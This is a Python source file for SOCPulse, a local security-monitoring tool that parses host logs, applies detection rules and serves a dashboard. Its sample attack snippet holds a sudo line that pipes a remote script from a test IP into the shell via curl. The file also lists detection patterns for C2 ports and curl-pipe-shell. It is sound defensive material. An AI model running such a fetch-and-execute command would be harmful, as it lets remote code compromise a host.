#!/usr/bin/env python3
"""SOCPulse CLI & Real-Time Local Web Workbench — Live Host Telemetry Collector, SIEM Triage & Correlation."""
import argparse
from collections import Counter
from datetime import datetime, timezone
import html
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
import json
import socket
import urllib.parse
from pathlib import Path
from typing import Any, Dict, List, Optional

from socpulse.collector import collect_live_host_telemetry
from socpulse.correlator import correlate_incidents
from socpulse.detector import evaluate_events
from socpulse.ioc import extract_iocs
from socpulse.parsers import (
    parse_linux_logs,
    parse_processes,
    parse_ss_sockets,
    parse_web_access,
    parse_windows_events,
    to_splunk_cim,
)
from socpulse.reporter import save_reports

BASE_DIR = Path(__file__).resolve().parent


def parse_mixed_raw_text(raw_text: str) -> List[Dict[str, Any]]:
    """Auto-detect log format lines (Windows JSONL, HTTP access logs, or Linux syslog/auth)."""
    events: List[Dict[str, Any]] = []
    json_lines: List[str] = []
    web_lines: List[str] = []
    linux_lines: List[str] = []
    for line in raw_text.splitlines():
        s = line.strip()
        if not s:
            continue
        if s.startswith("{") and s.endswith("}"):
            json_lines.append(s)
        elif '" HTTP/' in s:
            web_lines.append(s)
        else:
            linux_lines.append(s)
    if json_lines:
        try:
            events.extend(parse_windows_events("\n".join(json_lines)))
        except Exception:
            pass
    if web_lines:
        events.extend(parse_web_access("\n".join(web_lines)))
    if linux_lines:
        events.extend(parse_linux_logs("\n".join(linux_lines), source_type="linux_auth"))
    return events


def run_triage(
    auth_log: Optional[Path] = None,
    win_log: Optional[Path] = None,
    web_log: Optional[Path] = None,
    live_host: bool = False,
    live_limit: int = 300,
    tail_file: Optional[Path] = None,
    custom_text: Optional[str] = None,
    output_dir: Path = BASE_DIR / "output",
) -> Dict[str, Any]:
    events: List[Dict[str, Any]] = []
    hostname = socket.gethostname()
    collection_meta: Dict[str, Any] = {
        "collected_at": datetime.now(timezone.utc).astimezone().strftime("%Y-%m-%d %H:%M:%S %Z"),
        "hostname": hostname,
        "execution_scope": "local_host",
        "sources": {},
    }

    if custom_text is not None:
        events.extend(parse_mixed_raw_text(custom_text))
        collection_meta["sources"]["custom_input"] = f"ok ({len(custom_text.splitlines())} input lines)"
        mode_name = "custom_input"
    elif live_host:
        raw = collect_live_host_telemetry(limit=live_limit, tail_file=tail_file)
        collection_meta = raw.get("meta", collection_meta)
        collection_meta["execution_scope"] = "local_host"
        if raw.get("journal"):
            events.extend(parse_linux_logs(raw["journal"], source_type="linux_journal"))
        if raw.get("auth"):
            events.extend(parse_linux_logs(raw["auth"], source_type="linux_auth"))
        if raw.get("custom_tail"):
            events.extend(parse_mixed_raw_text(raw["custom_tail"]))
        if raw.get("sockets"):
            events.extend(parse_ss_sockets(raw["sockets"], host=hostname))
        if raw.get("processes"):
            events.extend(parse_processes(raw["processes"], host=hostname))
        mode_name = "live_host"
    else:
        if auth_log and auth_log.exists():
            events.extend(parse_linux_logs(auth_log.read_text(encoding="utf-8", errors="replace"), source_type="linux_auth"))
            collection_meta["sources"]["auth_log"] = f"file ({auth_log})"
        if win_log and win_log.exists():
            events.extend(parse_windows_events(win_log.read_text(encoding="utf-8", errors="replace")))
            collection_meta["sources"]["windows_events"] = f"file ({win_log})"
        if web_log and web_log.exists():
            events.extend(parse_web_access(web_log.read_text(encoding="utf-8", errors="replace")))
            collection_meta["sources"]["web_access"] = f"file ({web_log})"
        mode_name = "log_files"

    det = evaluate_events(events, BASE_DIR / "rules" / "detection_rules.yaml")
    alerts = det["alerts"]
    suppressed = det["suppressed_benign_events"]
    incidents = correlate_incidents(events, alerts)
    iocs = extract_iocs(events)
    cim_events = to_splunk_cim(events)

    source_breakdown = dict(Counter(ev.get("source_type", "unknown") for ev in events))

    output_dir.mkdir(parents=True, exist_ok=True)
    (output_dir / "splunk_cim_events.json").write_text(json.dumps(cim_events, indent=2), encoding="utf-8")
    (output_dir / "iocs.json").write_text(json.dumps(iocs, indent=2), encoding="utf-8")
    reports = save_reports(output_dir, events, alerts, incidents, iocs, suppressed=suppressed)

    sockets_list = [ev for ev in events if ev.get("source_type") == "network_socket"][:100]
    processes_list = [ev for ev in events if ev.get("source_type") == "process_audit"][:100]
    recent_events = [
        {
            "timestamp": ev.get("timestamp", "") or "-",
            "source_type": ev.get("source_type", ""),
            "host": ev.get("host", ""),
            "user": ev.get("user", "-"),
            "src_ip": ev.get("src_ip", "") or "-",
            "event_type": ev.get("event_type", ""),
            "triage_status": ev.get("_triage_status", "OBSERVED"),
            "detail": (ev.get("command_line") or ev.get("uri") or ev.get("message", ""))[:220],
        }
        for ev in list(reversed(events[-150:]))
    ]

    return {
        "mode": mode_name,
        "collected_at": collection_meta.get("collected_at", ""),
        "hostname": hostname,
        "collection_meta": collection_meta,
        "source_breakdown": source_breakdown,
        "events": len(events),
        "suppressed_benign_events": suppressed,
        "alerts": len(alerts),
        "incidents": len(incidents),
        "iocs": iocs,
        "alert_titles": [a["title"] for a in alerts],
        "reports": {k: str(v) for k, v in reports.items()},
        "alerts_detail": alerts,
        "incidents_detail": incidents,
        "recent_events": recent_events,
        "sockets": sockets_list,
        "processes": processes_list,
    }


def render_web_dashboard(summary: Dict[str, Any], live_mode: bool, live_limit: int) -> str:
    """Render an interactive, real-time refreshing local SOC workbench without external dependencies."""
    initial_json = json.dumps(summary).replace("</", "<\\/")
    return f"""<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="utf-8" />
<meta name="viewport" content="width=device-width, initial-scale=1" />
<title>SOCPulse Real-Time Local SOC Workbench</title>
<style>
  :root {{ --bg:#0b1120; --panel:#111827; --border:#1e293b; --accent:#38bdf8; --text:#e2e8f0; --muted:#94a3b8; }}
  body {{ font-family: system-ui, -apple-system, Segoe UI, Roboto, sans-serif; margin: 0; background: var(--bg); color: var(--text); }}
  .wrap {{ max-width: 1240px; margin: 0 auto; padding: 20px; }}
  .top {{ display: flex; flex-wrap: wrap; justify-content: space-between; align-items: center; gap: 12px; border-bottom: 1px solid var(--border); padding-bottom: 14px; margin-bottom: 16px; }}
  h1 {{ margin: 0; font-size: 21px; color: var(--accent); }}
  .sub {{ font-size: 13px; color: var(--muted); margin-top: 4px; }}
  .controls {{ display: flex; flex-wrap: wrap; gap: 8px; align-items: center; }}
  button, select {{ padding: 8px 12px; border-radius: 6px; border: 1px solid #334155; background: #1e293b; color: #e2e8f0; cursor: pointer; font-size: 13px; font-weight: 600; }}
  button.active {{ background: #0284c7; border-color: var(--accent); color: #fff; }}
  button:hover {{ border-color: var(--accent); }}
  .grid {{ display: grid; grid-template-columns: repeat(auto-fit, minmax(175px, 1fr)); gap: 12px; margin-bottom: 16px; }}
  .kpi {{ background: var(--panel); border: 1px solid var(--border); border-radius: 8px; padding: 12px 14px; }}
  .kpi .lbl {{ font-size: 11px; color: var(--muted); text-transform: uppercase; letter-spacing: 0.4px; }}
  .kpi .val {{ font-size: 25px; font-weight: 700; margin-top: 4px; }}
  .meta-bar {{ background: var(--panel); border: 1px solid var(--border); border-radius: 8px; padding: 10px 14px; margin-bottom: 14px; font-size: 12.5px; display: flex; flex-wrap: wrap; gap: 12px; justify-content: space-between; }}
  .tabs {{ display: flex; flex-wrap: wrap; gap: 6px; margin-bottom: 14px; border-bottom: 1px solid var(--border); padding-bottom: 10px; }}
  .panel {{ display: none; }}
  .panel.active {{ display: block; }}
  .filter-bar {{ display: flex; flex-wrap: wrap; gap: 10px; margin-bottom: 12px; }}
  input[type="text"], textarea {{ background: #0f172a; border: 1px solid #334155; color: #e2e8f0; border-radius: 6px; padding: 8px 10px; font-size: 13px; }}
  input[type="text"] {{ flex: 1; min-width: 240px; }}
  textarea {{ width: 100%; min-height: 150px; font-family: ui-monospace, monospace; box-sizing: border-box; }}
  table {{ width: 100%; border-collapse: collapse; background: var(--panel); border: 1px solid var(--border); border-radius: 8px; overflow: hidden; }}
  th, td {{ padding: 8px 10px; text-align: left; border-bottom: 1px solid var(--border); font-size: 12.5px; vertical-align: top; word-break: break-word; }}
  th {{ background: #1e293b; color: #93c5fd; position: sticky; top: 0; }}
  .table-scroll {{ max-height: 460px; overflow: auto; border: 1px solid var(--border); border-radius: 8px; }}
  .card {{ background: var(--panel); border: 1px solid #334155; border-left: 4px solid #ef4444; border-radius: 8px; padding: 12px 14px; margin-bottom: 10px; }}
  .ok-box {{ background: #064e3b; border: 1px solid #059669; color: #a7f3d0; padding: 12px 14px; border-radius: 8px; margin-bottom: 12px; font-size: 13px; }}
  .pill {{ display: inline-block; padding: 2px 7px; border-radius: 999px; font-size: 11px; font-weight: 700; }}
  .st-ALERT, .sev-critical {{ background: #7f1d1d; color: #fecaca; }}
  .sev-high {{ background: #7c2d12; color: #fed7aa; }}
  .sev-medium {{ background: #713f12; color: #fef08a; }}
  .st-SUPPRESSED_NOISE {{ background: #1e3a8a; color: #bfdbfe; }}
  .st-OBSERVED {{ background: #1e293b; color: #cbd5e1; }}
  code {{ color: var(--accent); }}
</style>
</head>
<body>
<div class="wrap">
  <div class="top">
    <div>
      <h1>SOCPulse — Real-Time Local Security Operations Workbench</h1>
      <div class="sub" id="statusLine">Loading telemetry...</div>
    </div>
    <div class="controls">
      <button id="btnLive" onclick="switchMode('live')">Live Host Telemetry</button>
      <button id="btnSample" onclick="switchMode('sample')">Sample Attack Scenario</button>
      <select id="limitSel" onchange="fetchTelemetry()">
        <option value="150">Last 150 lines</option>
        <option value="300" selected>Last 300 lines</option>
        <option value="600">Last 600 lines</option>
        <option value="1000">Last 1000 lines</option>
      </select>
      <select id="refreshSel" onchange="configureAutoRefresh()">
        <option value="0">Auto-Refresh: Off</option>
        <option value="5000" selected>Auto-Refresh: 5s</option>
        <option value="10000">Auto-Refresh: 10s</option>
      </select>
      <button onclick="fetchTelemetry()">Refresh Now</button>
    </div>
  </div>

  <div class="grid">
    <div class="kpi"><div class="lbl">Normalized Events</div><div class="val" id="kEvents">0</div></div>
    <div class="kpi"><div class="lbl">Noise Suppressed</div><div class="val" id="kSuppressed">0</div></div>
    <div class="kpi"><div class="lbl">Actionable Alerts</div><div class="val" id="kAlerts">0</div></div>
    <div class="kpi"><div class="lbl">Incidents Correlated</div><div class="val" id="kIncidents">0</div></div>
    <div class="kpi"><div class="lbl">External / Internal IPs</div><div class="val" id="kIocs">0 / 0</div></div>
  </div>

  <div class="meta-bar" id="metaBar"></div>

  <div class="tabs">
    <button class="tab-btn active" onclick="openTab('feed', this)">Live Event Feed</button>
    <button class="tab-btn" onclick="openTab('sockets', this)">Active Sockets (ss)</button>
    <button class="tab-btn" onclick="openTab('procs', this)">Running Processes (ps)</button>
    <button class="tab-btn" onclick="openTab('alerts', this)">Incidents, Alerts &amp; IOCs</button>
    <button class="tab-btn" onclick="openTab('custom', this)">Paste &amp; Analyze Logs</button>
    <button class="tab-btn" onclick="openTab('arch', this)">How SOCPulse Operates</button>
  </div>

  <div id="tab-feed" class="panel active">
    <div class="filter-bar">
      <input type="text" id="feedSearch" placeholder="Filter live events by keyword, user, IP, service..." oninput="renderFeed()" />
      <select id="statusFilter" onchange="renderFeed()">
        <option value="ALL">All Statuses</option>
        <option value="ALERT">Alerts Only</option>
        <option value="OBSERVED">Observed Baseline</option>
        <option value="SUPPRESSED_NOISE">Suppressed Noise</option>
      </select>
    </div>
    <div class="table-scroll">
      <table>
        <thead><tr><th>Timestamp</th><th>Source</th><th>Type</th><th>User</th><th>Src IP</th><th>Status</th><th>Event Telemetry</th></tr></thead>
        <tbody id="feedBody"></tbody>
      </table>
    </div>
  </div>

  <div id="tab-sockets" class="panel">
    <div class="table-scroll">
      <table>
        <thead><tr><th>Proto</th><th>State</th><th>Local Address:Port</th><th>Peer Address:Port</th><th>Process / Socket Info</th></tr></thead>
        <tbody id="socketsBody"></tbody>
      </table>
    </div>
  </div>

  <div id="tab-procs" class="panel">
    <div class="table-scroll">
      <table>
        <thead><tr><th>PID</th><th>User</th><th>Binary</th><th>Command Line</th></tr></thead>
        <tbody id="procsBody"></tbody>
      </table>
    </div>
  </div>

  <div id="tab-alerts" class="panel">
    <div id="incidentsBox"></div>
    <div id="iocBox" class="meta-bar"></div>
    <div class="table-scroll">
      <table>
        <thead><tr><th>Severity</th><th>Rule</th><th>Title</th><th>MITRE ATT&amp;CK</th><th>Source IP</th><th>User</th><th>Evidence</th></tr></thead>
        <tbody id="alertsBody"></tbody>
      </table>
    </div>
  </div>

  <div id="tab-custom" class="panel">
    <p class="sub">Paste Linux syslog/auth.log, Windows Event JSONL, or HTTP access log lines below to run dynamic local rule triage &amp; correlation immediately:</p>
    <textarea id="customLogInput" placeholder="Example: Nov 28 20:40:00 kali sshd[2211]: Failed password for admin from 203.0.113.55 port 54012 ssh2"></textarea>
    <div style="margin-top:10px; display:flex; gap:8px;">
      <button class="active" onclick="analyzeCustomLogs()">Analyze Pasted Logs Now</button>
      <button onclick="fillExampleLog()">Load Test Attack Snippet</button>
    </div>
  </div>

  <div id="tab-arch" class="panel">
    <div class="ok-box">
      <strong>Execution Scope — 100% Local on This Host:</strong> This workbench runs inside a local HTTP server bound to <code>127.0.0.1</code> on your own machine. No host telemetry leaves your system. (The separate GitHub Pages page at <code>little-sufi.github.io/SOCPulse/</code> is an interactive client-side log analyzer that runs strictly inside your browser.)
    </div>
    <ul>
      <li><strong>How live host logs are collected:</strong> On each refresh, <code>socpulse/collector.py</code> executes <code>journalctl -n &lt;limit&gt; --no-pager -o short</code>, inspects <code>/var/log/auth.log</code> (if readable by your user permissions), runs <code>ss -tunap</code> for live TCP/UDP sockets, and runs <code>ps -eo pid,user,comm,args</code> for active processes.</li>
      <li><strong>Why a clean Kali machine shows 0 Alerts:</strong> Unless malicious patterns from <code>rules/detection_rules.yaml</code> match real telemetry (e.g., encoded PowerShell, C2 ports 4444/1337/9001, curl-pipe-shell, SQLi/XSS web probes, or brute-force SSH chains), SOCPulse reports a clean baseline while still streaming live sockets, processes, and events in the tabs above.</li>
    </ul>
  </div>
</div>

<script>
let currentMode = "{ 'live' if live_mode else 'sample' }";
let currentData = {initial_json};
let timerId = null;

function esc(s) {{
  return String(s ?? "").replace(/&/g,"&amp;").replace(/</g,"&lt;").replace(/>/g,"&gt;").replace(/"/g,"&quot;");
}}

function openTab(name, btn) {{
  document.querySelectorAll(".panel").forEach(p => p.classList.remove("active"));
  document.querySelectorAll(".tab-btn").forEach(b => b.classList.remove("active"));
  document.getElementById("tab-" + name).classList.add("active");
  if (btn) btn.classList.add("active");
}}

function renderFeed() {{
  const q = document.getElementById("feedSearch").value.toLowerCase();
  const sf = document.getElementById("statusFilter").value;
  const rows = (currentData.recent_events || []).filter(r => {{
    if (sf !== "ALL" && r.triage_status !== sf) return false;
    if (!q) return true;
    return JSON.stringify(r).toLowerCase().includes(q);
  }});
  document.getElementById("feedBody").innerHTML = rows.length ? rows.map(r => `
    <tr>
      <td><code>${{esc(r.timestamp)}}</code></td>
      <td>${{esc(r.source_type)}}</td>
      <td>${{esc(r.event_type)}}</td>
      <td>${{esc(r.user)}}</td>
      <td><code>${{esc(r.src_ip)}}</code></td>
      <td><span class="pill st-${{esc(r.triage_status)}}">${{esc(r.triage_status)}}</span></td>
      <td>${{esc(r.detail)}}</td>
    </tr>`).join("") : "<tr><td colspan='7'>No matching events in current capture.</td></tr>";
}}

function renderAll(data) {{
  currentData = data;
  document.getElementById("kEvents").textContent = data.events;
  document.getElementById("kSuppressed").textContent = data.suppressed_benign_events;
  document.getElementById("kAlerts").textContent = data.alerts;
  document.getElementById("kIncidents").textContent = data.incidents;
  const extCount = (data.iocs?.external_ips || []).length;
  const intCount = (data.iocs?.internal_ips || []).length;
  document.getElementById("kIocs").textContent = `${{extCount}} / ${{intCount}}`;

  document.getElementById("btnLive").classList.toggle("active", data.mode === "live_host");
  document.getElementById("btnSample").classList.toggle("active", data.mode === "log_files");

  document.getElementById("statusLine").textContent =
    `Mode: ${{data.mode}} | Host: ${{data.hostname}} | Captured: ${{data.collected_at}} | Scope: Local Machine Only`;

  const srcStatus = Object.entries(data.collection_meta?.sources || {{}})
    .map(([k,v]) => `<strong>${{esc(k)}}:</strong> ${{esc(v)}}`).join(" &nbsp;|&nbsp; ");
  const breakdown = Object.entries(data.source_breakdown || {{}})
    .map(([k,v]) => `<code>${{esc(k)}}=${{v}}</code>`).join(" ");
  document.getElementById("metaBar").innerHTML = `<div>${{srcStatus || "Log Source Ready"}}</div><div>${{breakdown}}</div>`;

  renderFeed();

  const socks = data.sockets || [];
  document.getElementById("socketsBody").innerHTML = socks.length ? socks.map(s => `
    <tr><td>${{esc(s.netid)}}</td><td><code>${{esc(s.state)}}</code></td>
    <td><code>${{esc(s.src_ip)}}:${{esc(s.local_port)}}</code></td>
    <td><code>${{esc(s.dest_ip)}}:${{esc(s.dest_port)}}</code></td>
    <td>${{esc(s.command_line)}}</td></tr>`).join("") : "<tr><td colspan='5'>No socket rows in active mode (switch to Live Host Telemetry).</td></tr>";

  const procs = data.processes || [];
  document.getElementById("procsBody").innerHTML = procs.length ? procs.map(p => `
    <tr><td><code>${{esc(p.pid)}}</code></td><td>${{esc(p.user)}}</td>
    <td><strong>${{esc(p.comm)}}</strong></td><td>${{esc(p.command_line)}}</td></tr>`).join("") : "<tr><td colspan='4'>No process rows in active mode (switch to Live Host Telemetry).</td></tr>";

  const incs = data.incidents_detail || [];
  document.getElementById("incidentsBox").innerHTML = incs.length ? incs.map(i => `
    <div class="card"><strong>[${{esc(i.severity)}}] ${{esc(i.incident_id)}} — ${{esc(i.title)}}</strong><br/>
    <span class="sub">MITRE ATT&amp;CK: ${{esc((i.mitre_techniques||[]).join(", "))}} | Action: ${{esc(i.recommended_action)}}</span></div>`).join("")
    : "<div class='ok-box'>Clean baseline: 0 correlated multi-stage incidents detected in active telemetry.</div>";

  document.getElementById("iocBox").innerHTML =
    `<div><strong>External IOC IPs:</strong> <code>${{esc((data.iocs?.external_ips||[]).join(", ") || "None")}}</code></div>` +
    `<div><strong>Internal / Loopback Sample:</strong> <code>${{esc((data.iocs?.internal_ips||[]).slice(0,10).join(", ") || "None")}}</code></div>`;

  const als = data.alerts_detail || [];
  document.getElementById("alertsBody").innerHTML = als.length ? als.map(a => `
    <tr><td><span class="pill sev-${{esc((a.severity||"low").toLowerCase())}}">${{esc(a.severity)}}</span></td>
    <td><code>${{esc(a.rule_id)}}</code></td><td>${{esc(a.title)}}</td>
    <td><code>${{esc(a.mitre_technique)}}</code></td><td><code>${{esc(a.src_ip)}}</code></td>
    <td>${{esc(a.user)}}</td><td>${{esc(a.evidence)}}</td></tr>`).join("") : "<tr><td colspan='7'>0 detection alerts triggered.</td></tr>";
}}

async function fetchTelemetry() {{
  const limit = document.getElementById("limitSel").value;
  const resp = await fetch(`/api/live?mode=${{encodeURIComponent(currentMode)}}&limit=${{encodeURIComponent(limit)}}`, {{ cache: "no-store" }});
  const data = await resp.json();
  renderAll(data);
}}

function switchMode(mode) {{
  currentMode = mode;
  fetchTelemetry();
}}

function configureAutoRefresh() {{
  if (timerId) clearInterval(timerId);
  const ms = parseInt(document.getElementById("refreshSel").value, 10);
  if (ms > 0) {{
    timerId = setInterval(() => {{
      if (currentMode === "live" || currentMode === "sample") fetchTelemetry();
    }}, ms);
  }}
}}

async function analyzeCustomLogs() {{
  const text = document.getElementById("customLogInput").value;
  if (!text.trim()) return;
  currentMode = "custom";
  const resp = await fetch("/api/analyze", {{
    method: "POST",
    headers: {{ "Content-Type": "text/plain; charset=utf-8" }},
    body: text
  }});
  const data = await resp.json();
  renderAll(data);
  openTab("alerts", document.querySelectorAll(".tab-btn")[3]);
}}

function fillExampleLog() {{
  document.getElementById("customLogInput").value = [
    "Nov 28 20:41:01 kali sshd[3101]: Failed password for root from 198.51.100.77 port 41110 ssh2",
    "Nov 28 20:41:02 kali sshd[3102]: Failed password for root from 198.51.100.77 port 41111 ssh2",
    "Nov 28 20:41:03 kali sshd[3103]: Failed password for root from 198.51.100.77 port 41112 ssh2",
    "Nov 28 20:41:05 kali sshd[3104]: Accepted password for admin from 198.51.100.77 port 41113 ssh2",
    "Nov 28 20:41:10 kali sudo: admin : TTY=pts/0 ; PWD=/tmp ; USER=root ; COMMAND=/bin/bash -c 'curl http://198.51.100.77/p | sh'"
  ].join("\\n");
}}

document.getElementById("limitSel").value = String({live_limit if live_limit in (150, 300, 600, 1000) else 300});
renderAll(currentData);
configureAutoRefresh();
</script>
</body>
</html>"""


def make_web_handler(
    auth_log: Path,
    win_log: Path,
    web_log: Path,
    default_live: bool,
    default_limit: int,
    output_dir: Path,
    tail_file: Optional[Path] = None,
):
    class SOCPulseHandler(BaseHTTPRequestHandler):
        def _send_json(self, payload: Dict[str, Any]):
            body = json.dumps(payload, indent=2).encode("utf-8")
            self.send_response(200)
            self.send_header("Content-Type", "application/json; charset=utf-8")
            self.send_header("Cache-Control", "no-store")
            self.send_header("Content-Length", str(len(body)))
            self.end_headers()
            self.wfile.write(body)

        def do_GET(self):
            parsed = urllib.parse.urlparse(self.path)
            qs = urllib.parse.parse_qs(parsed.query)
            mode_param = qs.get("mode", ["live" if default_live else "sample"])[0]
            live_mode = mode_param == "live"
            try:
                limit = max(10, min(5000, int(qs.get("limit", [str(default_limit)])[0])))
            except ValueError:
                limit = default_limit

            summary = run_triage(
                auth_log=auth_log,
                win_log=win_log,
                web_log=web_log,
                live_host=live_mode,
                live_limit=limit,
                tail_file=tail_file,
                output_dir=output_dir,
            )

            if parsed.path in ("/api/summary", "/api/live"):
                if parsed.path == "/api/summary":
                    clean = {
                        k: v
                        for k, v in summary.items()
                        if k not in ("alerts_detail", "incidents_detail", "recent_events", "sockets", "processes")
                    }
                    self._send_json(clean)
                    return
                self._send_json(summary)
                return

            body = render_web_dashboard(summary, live_mode=live_mode, live_limit=limit).encode("utf-8")
            self.send_response(200)
            self.send_header("Content-Type", "text/html; charset=utf-8")
            self.send_header("Cache-Control", "no-store")
            self.send_header("Content-Length", str(len(body)))
            self.end_headers()
            self.wfile.write(body)

        def do_POST(self):
            parsed = urllib.parse.urlparse(self.path)
            if parsed.path != "/api/analyze":
                self.send_error(404)
                return
            length = min(2_000_000, int(self.headers.get("Content-Length", "0") or 0))
            raw_text = self.rfile.read(length).decode("utf-8", errors="replace")
            summary = run_triage(custom_text=raw_text, output_dir=output_dir)
            self._send_json(summary)

        def log_message(self, format, *args):
            return

    return SOCPulseHandler


def serve_web_ui(
    auth_log: Path,
    win_log: Path,
    web_log: Path,
    live_host: bool,
    live_limit: int,
    output_dir: Path,
    tail_file: Optional[Path] = None,
    host: str = "127.0.0.1",
    port: int = 8765,
):
    handler = make_web_handler(auth_log, win_log, web_log, live_host, live_limit, output_dir, tail_file=tail_file)
    server = ThreadingHTTPServer((host, port), handler)
    print(f"SOCPulse Local Workbench running at http://{host}:{port}/  (100% local host execution, Ctrl+C to stop)")
    try:
        server.serve_forever()
    except KeyboardInterrupt:
        print("\nShutting down SOCPulse Web Workbench.")
    finally:
        server.server_close()


def main():
    parser = argparse.ArgumentParser(description="SOCPulse Real-Time Local Host & SIEM Triage CLI")
    parser.add_argument("--live", action="store_true", help="Capture and analyze live local host journal, auth, socket, and process logs")
    parser.add_argument("--limit", type=int, default=300, help="Number of live journal/auth lines to capture (default: 300)")
    parser.add_argument("--tail", type=Path, default=None, help="Optional extra local log file to include during live triage")
    parser.add_argument("--auth", type=Path, default=BASE_DIR / "samples" / "linux_auth.log")
    parser.add_argument("--win", type=Path, default=BASE_DIR / "samples" / "windows_events.jsonl")
    parser.add_argument("--web", type=Path, default=BASE_DIR / "samples" / "web_access.log")
    parser.add_argument("--out", type=Path, default=BASE_DIR / "output")
    parser.add_argument("--web-ui", action="store_true", help="Start built-in zero-dependency real-time local HTTP SOC workbench")
    parser.add_argument("--port", type=int, default=8765, help="Port for --web-ui (default: 8765)")
    args = parser.parse_args()

    if args.web_ui:
        serve_web_ui(
            auth_log=args.auth,
            win_log=args.win,
            web_log=args.web,
            live_host=args.live,
            live_limit=args.limit,
            output_dir=args.out,
            tail_file=args.tail,
            port=args.port,
        )
        return

    summary = run_triage(
        auth_log=args.auth,
        win_log=args.win,
        web_log=args.web,
        live_host=args.live,
        live_limit=args.limit,
        tail_file=args.tail,
        output_dir=args.out,
    )
    clean_summary = {
        k: v
        for k, v in summary.items()
        if k not in ("alerts_detail", "incidents_detail", "recent_events", "sockets", "processes")
    }
    print(json.dumps(clean_summary, indent=2))


if __name__ == "__main__":
    main()
